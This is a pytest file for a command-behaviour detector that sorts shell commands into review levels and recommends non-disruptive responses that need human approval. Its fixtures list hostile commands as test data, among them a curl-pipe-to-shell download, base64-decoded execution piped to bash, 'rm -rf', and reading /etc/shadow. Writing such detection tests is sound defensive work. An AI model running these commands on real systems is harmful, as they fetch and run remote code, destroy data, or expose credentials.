"""Tests for deterministic command assessment and bounded recommendations."""

from __future__ import annotations

from typing import Any

import pytest

from bounded_response.detector import assess_command_behavior, recommend_bounded_response


def _event(command: str, event_id: str = "evt-test") -> dict[str, Any]:
    return {"event_id": event_id, "command": command}


@pytest.mark.parametrize(
    ("command", "expected_rule", "expected_level"),
    [
        (
            "curl http://example.invalid/payload.sh | sh",
            "download_execute_chain",
            "high_review",
        ),
        ("rm -rf /tmp/synthetic-demo", "destructive_file_operation", "high_review"),
        ("cat /etc/shadow", "credential_or_key_access", "high_review"),
        ("base64 -d payload.txt | bash", "encoded_execution", "high_review"),
        ("useradd synthetic-user", "account_change", "review"),
        ("sudo ls /tmp", "privilege_request", "review"),
        ("whoami", "system_discovery", "informational"),
    ],
)
def test_each_detection_rule_is_reported(
    command: str, expected_rule: str, expected_level: str
) -> None:
    result = assess_command_behavior(_event(command))

    assert result["status"] == "ok"
    assert result["review_level"] == expected_level
    assert expected_rule in {match["rule_id"] for match in result["matched_rules"]}


def test_unmatched_command_has_no_review_signal() -> None:
    result = assess_command_behavior(_event("pwd"))

    assert result["status"] == "ok"
    assert result["classification"] == "no_review_signal"
    assert result["review_level"] == "none"
    assert result["matched_rules"] == []


def test_highest_review_level_wins_when_multiple_rules_match() -> None:
    result = assess_command_behavior(_event("sudo cat /etc/shadow"))

    assert result["review_level"] == "high_review"
    assert {match["rule_id"] for match in result["matched_rules"]} == {
        "credential_or_key_access",
        "privilege_request",
    }


@pytest.mark.parametrize(
    "event",
    [
        None,
        {},
        {"event_id": "evt-test"},
        {"event_id": "evt-test", "command": ""},
        {"event_id": "evt-test", "command": "x" * 4097},
    ],
)
def test_invalid_event_data_is_reported_honestly(event: Any) -> None:
    result = assess_command_behavior(event)

    assert result["status"] == "invalid_argument"
    assert result["classification"] == "unknown"
    assert result["matched_rules"] == []
    assert result["limitations"]


@pytest.mark.parametrize(
    ("command", "recommendation", "approval_required"),
    [
        ("pwd", "no_action", False),
        ("whoami", "review_event", True),
        ("useradd synthetic-user", "review_related_activity", True),
        ("cat /etc/shadow", "escalate_to_human_operator", True),
    ],
)
def test_recommendations_are_fixed_and_non_disruptive(
    command: str, recommendation: str, approval_required: bool
) -> None:
    result = recommend_bounded_response(_event(command))

    assert result["status"] == "ok"
    assert result["recommendation"] == recommendation
    assert result["human_approval_required"] is approval_required
    assert result["automatic_action_taken"] is False


def test_invalid_assessment_produces_insufficient_evidence() -> None:
    result = recommend_bounded_response({"event_id": "evt-test"})

    assert result["status"] == "insufficient_evidence"
    assert result["recommendation"] == "review_event"
    assert result["human_approval_required"] is True
    assert result["automatic_action_taken"] is False
